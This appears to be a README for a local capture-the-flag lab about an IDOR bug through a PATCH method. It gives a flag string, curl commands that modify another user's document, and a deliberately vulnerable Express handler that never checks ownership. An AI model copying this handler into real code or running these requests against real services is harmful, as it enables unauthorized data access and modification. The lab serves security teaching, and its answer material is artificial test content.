# Method/Verb Bypass — Medium

**Category:** 05-idor
**Flag:** `FLAG{method_verb_bypass_medium_ok}`

## Objective

GET and DELETE are both fixed. PATCH, added later for renaming your
own documents, wasn't.

## Run

```bash
./run.sh   # port 13402
```

## Curl

```bash
curl -s -X POST http://localhost:13402/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}'
TOKEN=$(curl -s -X POST http://localhost:13402/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s -X PATCH http://localhost:13402/api/documents/1 \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"title":"pwned"}'
```

## The Bug

```js
app.patch('/api/documents/:id', auth, (req, res) => {
  const doc = documents.find((d) => d.id === Number(req.params.id));
  if (!doc) return res.status(404)...;    // 🚨 checks existence, not ownership
  if (req.body.title) doc.title = req.body.title;
  res.json(doc);                            // returns the full document, flag included
});
```

PATCH was bolted on for a "let me rename my own files" feature and
only ever checked that the document exists — never that it's yours.
